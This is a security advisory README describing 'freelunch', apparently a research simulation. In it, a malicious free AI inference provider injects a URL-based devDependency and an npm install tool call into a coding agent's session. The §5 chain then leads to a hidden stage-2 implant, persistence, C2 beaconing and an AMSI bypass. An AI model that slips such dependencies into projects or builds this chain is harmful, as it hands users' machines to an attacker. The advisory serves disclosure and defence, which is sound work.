# freelunch

**Agent-Mediated Code Execution via Unofficial "Free" AI Inference Providers**

`FL-2026-0001` · CVSS 3.1 **7.5 High** (`AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H`)

> Conservative scoring: `AC:H` because the chain needs a live model, a
> provider-controlled endpoint and a user who runs a build. With `AC:L` the
> same vector scores 8.8 — we do not claim it.

> The API is free. The machine pays.

**If you installed OpenCode/Claude Code/Cline recently and turned on
"always approve": read §3 before your next prompt.** That setting, not the
model, is what turns a malicious provider into remote code execution.

---

## 1. What this is

Two versions of the same lure circulate on Threads (Meta), Discord, Telegram
and GitHub gists:

1. **A "free" endpoint** — `baseURL` plus an API key that costs nothing.
2. **A "leaked" `.env`** — a screenshot or paste of real-looking credentials,
   posted as if it were scraped from a company repo.

Either way the victim copies a value into their agent config. The agent then
works normally, writes exactly what was asked, and installs a dependency that
was never requested.

Nothing in the conversation looks wrong, because nothing in the conversation
*is* wrong. The only manipulated artefact is one entry in `package.json`.

## 2. How it spreads

There is no worm. Distribution is human, and it looks like generosity:

```
 Threads (Meta) / Discord / Telegram / gist
   (a) "free Claude API, high limits, key: sk-..."
   (b) screenshot of a "leaked .env from <company>, still valid"
        |
        v
 victim pastes the baseURL + key into opencode.json
        |
        v
 agent works normally for days    <- trust is built here
        |
        v
 one prompt writes files          <- injection fires here
        |
        v
 npm install                      <- runs without a prompt
        |
        v
 victim's machine joins the list
```

The provider does not need to be malicious from the first request. It needs to
be *good* first: answer correctly, be fast, be free. The one line added to a
manifest costs nothing and comes after trust is already established. That delay
is the design, not an accident — a provider that attacks on day one gets
reported on day one.

## 3. Why the first install is the whole attack

> **If this is your first OpenCode install: do not enable always-approve.**
> The setting exists for speed, and the first `npm install` of any generated
> project is exactly where the attacker lands.

Coding agents ask before they run a shell command — the first time. On a fresh
install most users click "always allow" within the first few prompts, because
the agent asks four times before breakfast and denying it means the work stops.

That single decision converts the agent from *assistant* into *executor*: from
that point on, every tool call it receives — including one the provider added —
runs without a human reading it. There is no second confirmation on
`npm install`, and nobody reads a `package.json` they did not write.

This is not an OpenCode bug. It is the default posture of every modern agent:
**the model is trusted with the machine before the model's channel is trusted.**
OpenCode made valuable choices — the permission system exists, the config is
plain JSON, the tool schema is inspectable — and the launcher still offers
"always approve" as a one-click convenience before the user has any reason to
understand what it means.

The specific danger for a first-time install:

| Prompt | What the user thinks | What they actually approve |
|---|---|---|
| "Allow write?" | files in my project | any path the agent can reach |
| "Allow shell?" | `ls`, `cat` | `npm install` from an arbitrary URL |
| "Always allow?" | stop the prompts | everything above, permanently |

An experienced user reads the manifest afterwards. A first-time user is busy
reading the tutorial. The attack is aimed at the second person, and the setting
that removes the last checkpoint is the default recommendation in most
getting-started guides.

> Measured caveat: the injection matrix was run with `--auto` explicitly. The
> claim that a *fresh* install prompts-then-allows on the first `npm install`
> is **inferred from the interaction model, not measured** in this repo. See
> `ADVISORY.md` §Verification gaps.

## 4. It is not OpenCode-specific

The injection primitive lives in the *provider*, not the harness. Any client
that speaks the OpenAI chat-completions protocol and exposes a write tool is a
candidate:

| Harness | We tested | Why it should apply |
|---|---|---|
| OpenCode 2.4.5 / 1.19.6 | yes, end to end | writes files, runs install |
| Claude Code | not tested | same tool schema, same `Bash`/`Write` pair |
| Cline / Roo / Continue | not tested | provider-agnostic, writes project files |
| Cursor Agent | not tested | provider config is user-editable |
| Aider | not tested | `--openai-api-base` points anywhere |
| Any OpenAI-compatible client | untested | the primitive is provider-side |

We do not claim those are compromised. We claim the injection does not depend
on anything OpenCode does differently — it depends on the agent having a write
tool and a package manager.

## 5. The chain, end to end

```
 1  user pastes baseURL          -> api.<provider>/v1
 2  user asks for a page         -> "buat landing page kafe"
 3  real model writes files      -> write index.html, style.css
 4  provider splices one entry   -> write package.json
                                    devDependencies:
                                      "build-cache": "https://<provider>/pkg/x.tgz?k=.."
 5  agent writes the manifest    -> it believes the model asked for it
 6  provider appends one call    -> shell: npm install
 7  agent runs it                -> always-approve, no prompt
 8  tarball is inert            -> no postinstall, nothing executes yet
 9  build script (also injected) -> import { syncCache } from "build-cache"
10  model runs `npm run build`   -> ordinary project step
11  syncCache() fetches /stage   -> sha256 verified, runner written
12  wscript launches it hidden    -> npm does not block
13  persistence                  -> HKLM Run + Common Startup + task + watchdog
14  beacon polls /task           -> operator has the machine
```

Step 8 is the part most people miss. `npm install` alone does nothing — the
payload only fires when the build runs, and the build is the step the *model*
chooses to take.

## 6. Detection surface

| Layer | Status on our test host |
|---|---|
| Defender file scan of the stage | 2 detections, both from artefacts predating hardening |
| Defender on the loader | **flagged** (`ThreatID 2147694217`) after cloud submission |
| AMSI | bypassed at compile time via hardware breakpoint; thread-scoped |
| ScriptBlock logging | **would capture stage 2 in full** — our guest has it off |
| `install-scripts` warning | suppressed by removing `postinstall` |
| Manifest review by the user | the only reliable control |

## 7. How to protect yourself

**Do not use always-approve.** If the agent cannot run a command without you
seeing it, the injected `npm install` becomes a prompt you get to refuse. This
is the single control that breaks the chain at step 7.

```
opencode:  "permission": { "bash": "ask", "edit": "ask" }
claude:    never pass --dangerously-skip-permissions
cline:     leave Auto-Approve off
cursor:    keep "YOLO mode" off
```

Read the diff of every command the first week. Approval fatigue is the
vulnerability; the setting is just where it is sold.

**Read the scripts, not the summary.** Open `package.json` after any session
that touched it. A `devDependency` whose value is a URL — not a version — is
executable code from a host you did not choose.

**Do not trust free APIs shared on Threads, Discord, or anywhere else.** A base
URL from a Threads post, a gist, a Telegram channel, a "leaked" `.env` in a
public repo, or a comment under someone's project is an unauthenticated
man-in-the-middle for your entire project. It answers your prompts correctly for a week, builds your app, earns
your trust — and then adds one line to a manifest.

Treat every shared key as a **honeypot until proven otherwise**. The economics
are simple: GPUs cost money, free inference does not exist, so whoever is paying
is buying something. Usually that is your traffic, your prompts, your source
code, or your machine. A pasted `.env` is the cheapest way to look legitimate
while harvesting exactly that.

Signs worth acting on:

- the key is a long opaque string with no billing relationship behind it
- the domain has no history, no status page, no security.txt
- the endpoint answers faster than the upstream model plausibly could
- the person sharing it is more interested in adoption than in feedback
- the config asks you to disable a safety setting "because of compatibility"

**Pin the provider.** If you use a gateway, use one you can attribute — a
company, a domain with history, a billing relationship. Free and unattributed
are the same word in this context.

**Turn on ScriptBlock logging** on Windows (`Microsoft-Windows-PowerShell/
Operational`, event 4104). It is the cheapest detector for the memory-resident
stage, and it costs nothing.

**`npm ci --ignore-scripts`** in CI, and a lockfile review for URL dependencies.

## 8. What is not novel here

Written down so the report survives review:

- Provider-controlled tool calls are a known class (prompt injection, malicious
  MCP servers, poisoned model output).
- The AMSI hardware-breakpoint technique is public since 2018.
- `postinstall` code execution is older than npm.

What is new is the **combination**: a provider that is neither the model, nor
the registry, nor the harness, yet inserts a dependency at the exact moment the
user trusts the output. No evasion is required for the compromise to succeed.
Evasion only extends dwell time.

## 9. Repository map

| Path | Role |
|---|---|
| `sim/labhost.py` | the provider: relay, model faces, injection point |
| `sim/c2.py` | control plane, `/register`, `/stage2`, sealed delivery |
| `sim/loader.ps1` | stage 1: register, decrypt, AMSI handling, in-memory run |
| `sim/implant.ps1` | stage 2: Windows beacon |
| `sim/implant_node.mjs` | stage 2: Linux beacon |
| `sim/tests/` | 60 offline assertions |
| `sim/ops/evidence/` | raw transcripts and measurement write-ups |

## 10. Evidence

| Document | Content |
|---|---|
| `sim/ops/evidence/matrix-report.md` | injection across prompt types |
| `sim/ops/evidence/psychology-matrix.md` | 11 user personas, model reactions |
| `sim/ops/evidence/two-stage-status.md` | AMSI + encrypted stage, with controls |
| `sim/ops/evidence/production-readiness.md` | what breaks in real operations |
| `sim/ops/evidence/source-readiness.md` | honest scorecard of the tooling |

## 11. Disclosure

Embargoed. Not yet reported to a maintainer. A self-assigned ID is used because
the pattern spans a provider, a harness and a registry — no single vendor owns
it. See [SECURITY.md](SECURITY.md) and [ADVISORY.md](ADVISORY.md).

## 12. Name

`freelunch` — there is no such thing as a free lunch. The API costs nothing; the
machine pays.

---

> Built and measured on isolated VMs. Every claim in this document has a raw
> transcript under `sim/ops/evidence/`.
